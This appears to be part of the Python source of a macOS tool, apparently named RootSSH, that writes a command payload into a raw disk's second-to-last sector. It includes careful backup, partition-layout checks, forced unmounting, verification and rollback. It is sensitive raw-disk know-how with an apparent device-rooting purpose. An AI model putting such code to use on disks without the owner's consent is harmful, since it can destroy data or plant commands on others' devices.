        try:
            header, data = parse_backup(raw)
        except Exception as e:
            msg = str(e)
            if '未识别' in msg or '格式' in msg:
                saw_legacy = True
            else:
                saw_corrupt = True
            continue
        try:
            if header.get('kind') == 'snapshot':
                if (header.get('media_id') == cur_id
                        and header.get('total_bytes') == int(info['total_bytes'])):
                    saw_snapshot = True
                continue
            if header.get('id_source') != 'uuid':
                saw_weak = True
                continue
            validate_backup_for_disk(header, data, info, lba, in_sector, sector_off,
                                     require_strong=True)
            candidates.append((header.get('created') or '', os.path.getmtime(path),
                               path, header, data))
        except Exception:
            saw_mismatch = True
            continue
    if not candidates:
        if saw_snapshot:
            raise ValueError('只找到写入后的快照备份（snapshot），没有原始扇区备份，拒绝恢复')
        if saw_weak:
            raise ValueError('找到的备份介质标识不足（缺少 UUID，仅型号+容量+块长相同），拒绝自动恢复')
        if saw_legacy:
            raise ValueError('找到的备份是旧版/未识别格式，缺少介质标识与校验，无法确认属于当前盘，已拒绝恢复')
        if saw_corrupt:
            raise ValueError('找到的备份文件残缺或校验失败，已拒绝恢复')
        if saw_mismatch:
            raise ValueError('找到的备份与当前盘的介质标识/容量/块长/位置不匹配，拒绝恢复')
        raise ValueError('没有找到该盘的原始扇区备份')
    candidates.sort(key=lambda x: (x[0], x[1]))
    _, _, path, header, data = candidates[-1]
    return path, header, data


def _is_zero(b: bytes) -> bool:
    return all(x == 0 for x in b)


def _mbr_entries(block0: bytes):
    entries = []
    for i in range(4):
        off = 446 + i * 16
        if off + 16 > len(block0):
            break
        ptype = block0[off + 4]
        start = struct.unpack_from('<I', block0, off + 8)[0]
        count = struct.unpack_from('<I', block0, off + 12)[0]
        if ptype != 0 and count > 0:
            entries.append((ptype, start, count))
    return entries


def _read_layout_blocks(block0, read_block, total_bytes, bps):
    """返回构成布局指纹的块序列；GPT 头/项/备份头/备份项读取失败返回 None。"""
    blocks = [bytes(block0)]
    entries = _mbr_entries(block0)
    if not any(t == 0xEE for t, _, _ in entries):
        return blocks
    total_blocks = total_bytes // bps if bps else 0
    hdr = read_block(1)
    if not hdr or len(hdr) != bps or hdr[:8] != b'EFI PART':
        return None
    part_lba = struct.unpack_from('<Q', hdr, 72)[0]
    num = struct.unpack_from('<I', hdr, 80)[0]
    esz = struct.unpack_from('<I', hdr, 84)[0]
    if esz < 128 or num == 0 or num > 4096:
        return None
    ent_blocks = (num * esz + bps - 1) // bps
    if part_lba < 2 or part_lba + ent_blocks > total_blocks:
        return None
    if total_blocks - 1 - ent_blocks < 0:
        return None
    blocks.append(bytes(hdr))
    for k in range(ent_blocks):
        blk = read_block(part_lba + k)
        if not blk or len(blk) != bps:
            return None
        blocks.append(bytes(blk))
    bak_hdr = read_block(total_blocks - 1)
    if not bak_hdr or len(bak_hdr) != bps:
        return None
    blocks.append(bytes(bak_hdr))
    for k in range(ent_blocks):
        blk = read_block(total_blocks - 1 - ent_blocks + k)
        if not blk or len(blk) != bps:
            return None
        blocks.append(bytes(blk))
    return blocks


def layout_fingerprint_from_blocks(block0, read_block, total_bytes, bps) -> str:
    blocks = _read_layout_blocks(block0, read_block, total_bytes, bps)
    if blocks is None:
        return ''
    h = hashlib.sha256()
    for b in blocks:
        h.update(b)
    return h.hexdigest()


def layout_fingerprint(info: dict) -> str:
    bps = int(info['bps'] or 512)
    f, _ = _open_disk_read(info)
    if f is None:
        return ''
    with f:
        def read_block(n):
            try:
                f.seek(int(n) * bps)
                return f.read(bps)
            except Exception:
                return b''
        block0 = read_block(0)
        if len(block0) != bps:
            return ''
        return layout_fingerprint_from_blocks(block0, read_block, int(info['total_bytes']), bps)


def target_region_status(block0: bytes, read_block, total_bytes: int, bps: int,
                         target_off: int, target_len: int):
    """判断目标区间能否被证明不在任何分区/分区表元数据内（纯函数，便于测试）。
    未知布局（全零/空 MBR/无有效分区表）一律按无法证明处理；并校验 MBR 有效性、
    GPT 主/备份元数据与目标块当前为空。无法证明空闲时返回 (False, 原因)。"""
    if not block0 or len(block0) != bps:
        return False, '读不到首块'
    total_blocks = total_bytes // bps if bps else 0
    total512 = total_bytes // 512
    t_start, t_end = target_off, target_off + target_len

    def overlap(a, b):
        return a < t_end and t_start < b

    if len(block0) < 512 or block0[510:512] != b'\x55\xaa':
        if _is_zero(block0):
            return False, '首块全零且无有效分区表（布局未知），无法证明目标扇区空闲'
        return False, '首块无有效分区表但含数据（可能是无分区文件系统），无法证明目标扇区空闲'
    entries = _mbr_entries(block0)
    if not entries:
        return False, '首块无有效分区表项（空/无效 MBR，布局未知），无法证明目标扇区空闲'
    for ptype, start, count in entries:
        if start == 0 or (ptype != 0xEE and start + count > total512 + 1):
            return False, 'MBR 分区表项参数无效（起始扇区 %d，扇区数 %d），无法证明目标扇区空闲' % (start, count)
    for ptype, start, count in entries:
        if ptype == 0xEE:
            hdr = read_block(1)
            if not hdr or len(hdr) < 92 or hdr[:8] != b'EFI PART':
                return False, '检测到 GPT 保护分区但读不到有效 GPT 头，无法证明目标扇区空闲'
            part_lba = struct.unpack_from('<Q', hdr, 72)[0]
            num = struct.unpack_from('<I', hdr, 80)[0]
            esz = struct.unpack_from('<I', hdr, 84)[0]
            if esz < 128 or num == 0 or num > 4096:
                return False, 'GPT 分区表参数异常，无法证明目标扇区空闲'
            ent_blocks = (num * esz + bps - 1) // bps
            if part_lba < 2 or part_lba + ent_blocks > total_blocks:
                return False, 'GPT 分区项区域越界，无法证明目标扇区空闲'
            if overlap(part_lba * bps, (part_lba + ent_blocks) * bps):
                return False, '目标扇区落在主 GPT 分区项区域内'
            bak_start = (total_blocks - 1 - ent_blocks) * bps
            bak_end = total_blocks * bps
            if bak_start < 0 or overlap(bak_start, bak_end):
                return False, '目标扇区落在备份 GPT 分区表/头区域内'
            raw = bytearray()
            for k in range(ent_blocks):
                blk = read_block(part_lba + k)
                if not blk or len(blk) != bps:
                    return False, '读 GPT 分区项失败，无法证明目标扇区空闲'
                raw.extend(blk)
            for i in range(num):
                e = raw[i * esz:(i + 1) * esz]
                if len(e) < 48:
                    break
                if _is_zero(e[:16]):
                    continue
                s = struct.unpack_from('<Q', e, 32)[0]
                en = struct.unpack_from('<Q', e, 40)[0]
                if s <= en and overlap(s * bps, (en + 1) * bps):
                    return False, '目标扇区落在 GPT 分区 #%d 内' % (i + 1)
        else:
            for unit in (512, bps):
                if overlap(start * unit, (start + count) * unit):
                    return False, '目标扇区落在 MBR 分区内（起始扇区 %d，扇区数 %d）' % (start, count)
    # 校验目标块本身为空（盘尾已有数据/元数据时不能声称空闲）
    target_block_idx = target_off // bps
    tb = read_block(target_block_idx)
    if not tb or len(tb) != bps:
        return False, '读目标扇区失败，无法证明目标扇区空闲'
    if not _is_zero(tb):
        return False, '目标扇区已有数据，无法证明目标扇区空闲'
    return True, '目标扇区位于所有分区/分区表元数据之外且当前为空'


def _open_disk_read(info: dict):
    errs = []
    for path in (info['raw'], info['node']):
        try:
            return open(path, 'rb'), errs
        except OSError as e:
            errs.append('%s -> %s(%s)' % (path, e.strerror or e, e.errno))
    return None, errs


def check_target_idle(dev: str, info: dict = None):
    """只读检查目标扇区能否被证明空闲。返回 (idle, reason)。"""
    info = info or disk_info(dev)
    bps = int(info['bps'] or 512)
    sector_off, _, _ = _payload_offset(int(info['total_bytes']), bps)
    f, errs = _open_disk_read(info)
    if f is None:
        return False, '无法只读打开设备检查分区表（%s）' % '；'.join(errs)
    with f:
        def read_block(n):
            try:
                f.seek(int(n) * bps)
                return f.read(bps)
            except Exception:
                return b''
        block0 = read_block(0)
        return target_region_status(block0, read_block, int(info['total_bytes']),
                                    bps, sector_off, bps)


def _mounted_volumes(diskname: str):
    """列出挂在 diskN 上的、真正处于挂载状态的卷设备（从 mount 输出取）。"""
    out = _sp.run(['mount'], capture_output=True, text=True).stdout
    vols = []
    for line in out.splitlines():
        if not line.startswith('/dev/'):
            continue
        node = line.split()[0]
        if _re.match(r'/dev/%ss\d+' % _re.escape(diskname), node):
            vols.append(node)
    return vols


def _associated_volumes(diskname: str):
    """核对关联卷挂载状态：mount 输出 + diskutil list -plist 的子设备 MountPoint。"""
    vols = set(_mounted_volumes(diskname))
    try:
        r = _sp.run(['diskutil', 'list', '-plist', '/dev/' + diskname], capture_output=True)
        pl = _plist.loads(r.stdout)
        for sub in pl.get('AllDisks', []):
            if sub == diskname:
                continue
            rr = _sp.run(['diskutil', 'info', '-plist', '/dev/' + sub], capture_output=True)
            p2 = _plist.loads(rr.stdout)
            mp = p2.get('MountPoint') or ''
            if mp or p2.get('Mounted') is True:
                vols.add('/dev/' + sub)
    except Exception:
        pass
    return sorted(vols)


def unmount_volumes(dev: str):
    """把整盘写之前必须卸载该盘上的所有卷。
    卷处于挂载状态时，即便 root 写 /dev/rdiskN 也会得到 EPERM（Operation not permitted），
    表现为「需要管理员权限写盘」——那是内核拒绝，不是密码问题。"""
    diskname = _base_disk(dev).replace('rdisk', 'disk')
    before = _associated_volumes(diskname)
    r = _sp.run(['diskutil', 'unmountDisk', 'force', '/dev/' + diskname],
                capture_output=True, text=True)
    after = _associated_volumes(diskname)
    ok = (r.returncode == 0 and not after)
    return dict(before=before, after=after, rc=r.returncode, ok=ok,
                msg=(r.stdout + r.stderr).strip())


def read_payload(dev: str):
    """读载荷所在的整个扇区，返回 (512 字节载荷区, 设备信息, LBA)。"""
    info = disk_info(dev)
    bps = info['bps'] or 512
    sector_off, in_sector, lba = _payload_offset(info['total_bytes'], bps)
    with open(info['raw'], 'rb') as f:
        f.seek(sector_off)
        buf = f.read(bps)
    if len(buf) != bps:
        raise IOError('读扇区失败（只读到 %d / %d 字节）' % (len(buf), bps))
    return buf[in_sector:in_sector + 512], info, lba


def disk_flags(dev: str) -> dict:
    """从 diskutil info -plist 取可写性与设备类型，用于写盘前预检与失败诊断。"""
    diskname = _base_disk(dev).replace('rdisk', 'disk')
    out = _sp.run(['diskutil', 'info', '-plist', '/dev/' + diskname], capture_output=True)
    try:
        pl = _plist.loads(out.stdout)
    except Exception:
        return {}
    keep = ('Writable', 'WritableMedia', 'WritableVolume', 'ReadOnlyMedia',
            'ReadOnlyVolume', 'VirtualOrPhysical', 'RemovableMedia',
            'Ejectable', 'Internal', 'DeviceBlockSize', 'TotalSize', 'MediaName',
            'Content', 'TimeMachine', 'OSInternalMedia')
    return {k: pl[k] for k in keep if k in pl}


def open_disk_write(info: dict):
    """打开整盘设备用于写入。
    macOS 上 /dev/rdiskN（字符/raw）与 /dev/diskN（块/buffered）是两条独立路径，
    某些 USB 桥接芯片、虚拟盘、或 4Kn 设备只允许其中一条可写，另一条直接 EPERM/EINVAL。
    所以两条都试，成功即用。"""
    errs = []
    for path in (info['raw'], info['node']):
        try:
            f = open(path, 'r+b')
            return f, path, errs
        except OSError as e:
            errs.append('%s -> %s(%s)' % (path, e.strerror or e, e.errno))
    raise PermissionError('两条写盘路径都被拒绝：' + '；'.join(errs))


def tcc_hint(euid: int, errs: dict) -> str:
    """EPERM(1) 在 macOS 上有两种成因，euid 是决定性判据：
    非 root 打开整盘设备本就返回 EPERM（不是 EACCES），root 则不该被拒。
    所以 euid=0 仍 EPERM，只能是 TCC（完全磁盘访问）在内核层拦截。"""
    if all(v == 'ok' for v in errs.values()):
        return ''
    if euid != 0:
        return ('当前进程 euid=%d，不是 root。整盘设备写打开对非 root 一律返回 '
                'EPERM(1)，请确认提权（输入管理员密码）这一步真的执行了' % euid)
    return ('当前进程 euid=0（已是 root）却仍被 EPERM 拒绝，说明是 macOS 的 TCC 策略拦截，'
            'root 不能绕过。解决：系统设置 → 隐私与安全性 → 完全磁盘访问，'
            '添加 RootSSH.app 并勾选，然后完全退出 App 重开')


def diagnose(dev: str) -> dict:
    """写盘前/失败后的完整诊断：euid、设备属性、挂载状态、两条写路径的写探针。"""
    info = disk_info(dev)
    flags = disk_flags(dev)
    mounts = _associated_volumes(_base_disk(dev).replace('rdisk', 'disk'))
    euid = os.geteuid()
    probes = {}
    for path in (info['raw'], info['node']):
        try:
            fd = os.open(path, os.O_RDWR)
            os.close(fd)
            probes[path] = 'ok'
        except OSError as e:
            probes[path] = '%s(%s)' % (e.strerror or e, e.errno)
    return dict(euid=euid, is_root=(euid == 0),
                tcc_hint=tcc_hint(euid, probes),
                device=info['node'], raw=info['raw'], model=info['model'],
                total_bytes=info['total_bytes'], bps=info['bps'],
                sectors=info['sectors'], mounted_volumes=mounts,
                media_id=info.get('media_id') or '',
                writable=flags.get('Writable'), writable_media=flags.get('WritableMedia'),
                read_only_media=flags.get('ReadOnlyMedia'),
                virtual_or_physical=flags.get('VirtualOrPhysical'),
                internal=flags.get('Internal'), ejectable=flags.get('Ejectable'),
                content=flags.get('Content'), time_machine=flags.get('TimeMachine'),
                write_probe=probes)


def _same_device(dev: str, info: dict):
    """核对当前设备是否仍是原设备（介质标识/容量/块长/位置一致）。返回 (ok, reason)。"""
    try:
        cur = disk_info(dev)
    except Exception as e:
        return False, '无法读取设备信息（%s）' % e
    cur_id = cur.get('media_id') or media_identity(cur)
    if cur_id != (info.get('media_id') or media_identity(info)):
        return False, '介质标识已变化'
    if int(cur.get('total_bytes') or 0) != int(info.get('total_bytes') or 0):
        return False, '容量已变化'
    if int(cur.get('bps') or 0) != int(info.get('bps') or 0):
        return False, '块长已变化'
    try:
        cur_bps, _, cur_in, cur_lba = _geometry(cur)
        exp_bps, _, exp_in, exp_lba = _geometry(info)
    except Exception as e:
        return False, '几何计算失败（%s）' % e
    if (cur_bps, cur_in, cur_lba) != (exp_bps, exp_in, exp_lba):
        return False, '目标几何已变化'
    return True, ''


def _rollback_block(dev: str, info: dict, path: str, sector_off: int, bps: int, data: bytes) -> str:
    """写回原扇区并回读验证；回写前必须核对原设备身份和几何，不能确认时禁止回写并报告未执行。"""
    ok, why = _same_device(dev, info)
    if not ok:
        return '未执行（无法确认原设备身份/几何：%s）' % why
    try:
        f = open(path, 'r+b')
    except OSError as e:
        return '失败（打开设备被拒：%s）' % (e.strerror or e)
    err = None
    pre_msg = ''
    try:
        ok2, why2 = _same_device(dev, info)
        if not ok2:
            pre_msg = '未执行（打开后无法确认原设备身份/几何：%s）' % why2
        else:
            f.seek(sector_off)
            f.write(bytes(data))
            f.flush()
            os.fsync(f.fileno())
    except OSError as e:
        err = e
    finally:
        try:
            f.close()
        except OSError as e:
            if err is None:
                err = e
    if pre_msg:
        return pre_msg
    if err is not None:
        return '失败（写入/同步/关闭：%s）' % (getattr(err, 'strerror', None) or err)
    try:
        with open(path, 'rb') as rf:
            rf.seek(sector_off)
            back = rf.read(bps)
    except OSError as e:
        return '失败（回读：%s）' % (e.strerror or e)
    if len(back) != bps:
        return '失败（回读短读 %d/%d 字节）' % (len(back), bps)
    if back != bytes(data):
        diff = next((i for i in range(bps) if back[i] != data[i]), -1)
        return '失败（回读第 %d 字节不一致）' % diff
    return '成功（已写回原扇区并回读一致）'


def _verify_block(dev: str, info: dict, path: str, sector_off: int, bps: int, expected: bytes):
    """核对原设备身份/几何后关句柄重新打开整块回读；返回空串表示一致，否则失败原因。"""
    ok, why = _same_device(dev, info)
    if not ok:
        return '设备身份/几何已变化（%s），无法确认原设备' % why
    try:
        with open(path, 'rb') as rf:
            rf.seek(sector_off)
            back = rf.read(bps)
    except OSError as e:
        return '重新打开失败（%s）' % (e.strerror or e)
    if len(back) != bps:
        return '短读（只读到 %d / %d 字节）' % (len(back), bps)
    if back != bytes(expected):
        diff = next((i for i in range(bps) if back[i] != expected[i]), -1)
        return ('第 %d 字节不一致（读出 0x%02x，应为 0x%02x）'
                % (diff, back[diff] if diff >= 0 else 0, expected[diff] if diff >= 0 else 0))
    return ''


def verify_post_state(header, data, cur: bytes, in_sector: int, bps: int) -> str:
    """恢复前比对当前盘面是否仍处于预期写后状态（布局/非目标字节/目标区）。"""
    if len(cur) != bps:
        return '读取当前扇区长度不符（%d/%d 字节）' % (len(cur), bps)
    if _sha256_hex(cur) == header.get('post_sha256'):
        return ''
    for i in range(bps):
        if in_sector <= i < in_sector + 512:
            continue
        if cur[i] != data[i]:
            return '盘面非目标字节已变化（第 %d 字节），拒绝恢复' % i
    target = bytes(cur[in_sector:in_sector + 512])
    if _sha256_hex(target) == header.get('payload_sha256'):
        return ''
    if target == bytes(data[in_sector:in_sector + 512]):
        return ''
    if target.startswith(SIG) and b'E:REMOVE_CMD=' in target:
        return ''
    return '目标区内容与预期写入后状态不符（可能已重新分区/被其他数据占用），拒绝恢复'


def write_tail(dev: str, cmd: bytes, allow_dedicated: bool = False, expect: dict = None):
    """只写磁盘 N-2 扇区。不保证保留盘上原有文件：无法证明目标区间空闲时默认
    拒绝；仅当明确确认使用已备份的专用盘（allow_dedicated=True）才继续。
    备份持久化并校验后才改盘；写入/验证/回退状态分开报告；同盘互斥。"""
    info = validate_target(dev)
    _check_expect(dev, info, expect)
    bps, sector_off, in_sector, lba = _geometry(info)
    sec = build_payload_sector(cmd)

    with _DiskLock(info):
        idle, idle_reason = check_target_idle(dev, info)
        if not idle and not allow_dedicated:
            raise IOError('无法证明目标扇区空闲：%s。继续可能覆盖文件内容或分区元数据，'
                          '已拒绝写入（未修改原盘）。请改用专用空盘，或在确认这是已备份的'
                          '专用盘后明确确认。' % idle_reason)
        layout_sha = layout_fingerprint(info)
        if not layout_sha:
            raise IOError('无法读取磁盘分区布局，已中止写入（未修改原盘）；'
                          '写入=未执行；验证=未执行；回退=不需要')

        um = unmount_volumes(dev)
        if um.get('rc') != 0 or um.get('after'):
            raise IOError('卸载卷失败（rc=%s，仍有卷挂载：%s；%s）。已停止写入（未修改原盘）'
                          % (um.get('rc'), ', '.join(um.get('after') or []) or '无',
                             (um.get('msg') or '')[:200]))

        try:
            f, used, _ = open_disk_write(info)
        except PermissionError:
            d = diagnose(dev)
            raise PermissionError(d.get('tcc_hint') or '两条写盘路径都被内核拒绝（见诊断日志）')

        # 打开后再次核对身份/几何与确认时的期望
        ok, why = _same_device(dev, info)
        if not ok:
            try:
                f.close()
            except OSError:
                pass
            raise IdentityMismatch('设备身份/几何与确认时不一致（打开后核对：%s），已取消操作（未修改原盘）。' % why)
        _check_expect(dev, info, expect)

        orig = None
        buf = None
        kind = ''
        backup_name = ''
        err = None
        write_attempted = False
        try:
            f.seek(sector_off)
            orig = f.read(bps)
            if len(orig) != bps:
                raise IOError('读原扇区失败（只读到 %d / %d 字节），未写入；'
                              '写入=未执行；验证=未执行；回退=不需要' % (len(orig), bps))
            kind = classify_sector_kind(orig[in_sector:in_sector + 512])
            expected_post = bytearray(orig)
            expected_post[in_sector:in_sector + 512] = sec
            backup_name, _, _ = save_backup(
                kind, orig, info, lba, in_sector, sector_off, dev,
                layout_sha, _sha256_hex(expected_post), _sha256_hex(sec))
            buf = bytearray(orig)
            buf[in_sector:in_sector + 512] = sec
            write_attempted = True
            f.seek(sector_off)
            f.write(bytes(buf))
            f.flush()
            os.fsync(f.fileno())
        except Exception as e:
            err = e
        finally:
            try:
                f.close()
            except Exception as e:
                if err is None:
                    err = e
        if err is not None:
            if not write_attempted:
                msg = str(err)
                if '未修改原盘' in msg or '未写入' in msg or '写入=未执行' in msg:
                    raise err if isinstance(err, IOError) else IOError(msg)
                raise IOError('写盘前失败（%s）；写入=未执行；验证=未执行；回退=不需要' % msg)
            rb = _rollback_block(dev, info, used, sector_off, bps, orig)
            reason = getattr(err, 'strerror', None) or err
            raise IOError('写 %s 失败（%s）；写入=失败；验证=未执行；回退=%s'
                          % (used, reason, rb))

        verify_err = _verify_block(dev, info, used, sector_off, bps, bytes(buf))
        if verify_err:
            rb = _rollback_block(dev, info, used, sector_off, bps, orig)
            raise IOError('回读校验失败：%s；写入=成功；验证=失败；回退=%s' % (verify_err, rb))
        return dict(info=info, lba=lba, backup=backup_name, unmounted=um.get('before') or [],
                    path=used, kind=kind, idle=idle, idle_reason=idle_reason,
                    in_sector=in_sector, layout_sha256=layout_sha,
                    write_state='成功', verify_state='一致（整块 %d 字节）' % bps,
                    rollback_state='不需要')


def restore_sector(dev: str, header, data: bytes, expect: dict = None,
                   require_strong: bool = True):
    """把已校验的原始扇区备份写回；分开报告写入/验证/回退状态。
    只接受已识别格式且介质标识/容量/块长/位置匹配的原始备份；恢复前核对布局与
    预期写后状态，只替换目标区并整块回读验证；短读/身份变化立即中止。"""
    info = validate_target(dev)
    _check_expect(dev, info, expect)
    bps, sector_off, in_sector, lba = _geometry(info)
    validate_backup_for_disk(header, data, info, lba, in_sector, sector_off,
                             require_strong=require_strong)
    data = bytes(data)

    with _DiskLock(info):
        layout_now = layout_fingerprint(info)
        if not layout_now or layout_now != header.get('layout_sha256'):
            raise IOError('磁盘分区布局已变化或无法确认（备份 %s，当前 %s），拒绝恢复；'
                          '写入=未执行；验证=未执行；回退=不需要'
                          % (str(header.get('layout_sha256'))[:12], layout_now[:12] or '未知'))

        um = unmount_volumes(dev)
        if um.get('rc') != 0 or um.get('after'):
            raise IOError('卸载卷失败（rc=%s，仍有卷挂载：%s；%s）。已停止恢复（未修改原盘）'
                          % (um.get('rc'), ', '.join(um.get('after') or []) or '无',
                             (um.get('msg') or '')[:200]))
        try:
            f, used, _ = open_disk_write(info)
        except PermissionError:
            d = diagnose(dev)
            raise PermissionError(d.get('tcc_hint') or '两条写盘路径都被内核拒绝（见诊断日志）')

        ok, why = _same_device(dev, info)
        if not ok:
            try:
                f.close()
            except OSError:
                pass
            raise IdentityMismatch('设备身份/几何与确认时不一致（打开后核对：%s），已取消恢复（未修改原盘）。' % why)
        _check_expect(dev, info, expect)

        cur = None
        new_block = None
        err = None
        write_attempted = False
        try:
            f.seek(sector_off)
            cur = f.read(bps)
            if len(cur) != bps:
                raise IOError('读取当前扇区失败（只读到 %d / %d 字节），未写入；'
                              '写入=未执行；验证=未执行；回退=不需要' % (len(cur), bps))
            post_err = verify_post_state(header, data, cur, in_sector, bps)
            if post_err:
                raise IOError('%s；写入=未执行；验证=未执行；回退=不需要' % post_err)
            new_block = bytearray(cur)
            new_block[in_sector:in_sector + 512] = data[in_sector:in_sector + 512]
            write_attempted = True
            f.seek(sector_off)
            f.write(bytes(new_block))
            f.flush()
            os.fsync(f.fileno())
        except Exception as e:
            err = e
        finally:
            try:
                f.close()
            except Exception as e:
                if err is None:
                    err = e
        if err is not None:
            if not write_attempted:
                msg = str(err)
                if '未写入' in msg or '写入=未执行' in msg:
                    raise err if isinstance(err, IOError) else IOError(msg)
                raise IOError('恢复写盘前失败（%s）；写入=未执行；验证=未执行；回退=不需要' % msg)
            rb = _rollback_block(dev, info, used, sector_off, bps, cur)
            reason = getattr(err, 'strerror', None) or err
            raise IOError('恢复写入失败（%s）；写入=失败；验证=未执行；回退=%s'
                          % (reason, rb))

        verify_err = _verify_block(dev, info, used, sector_off, bps, bytes(new_block))
        if verify_err:
            rb = _rollback_block(dev, info, used, sector_off, bps, cur)
            raise IOError('恢复后回读校验失败：%s；写入=成功；验证=失败；回退=%s'
                          % (verify_err, rb))
        return dict(lba=lba, path=used, in_sector=in_sector,
                    write_state='成功', verify_state='一致（整块 %d 字节）' % bps,
                    rollback_state='不需要')
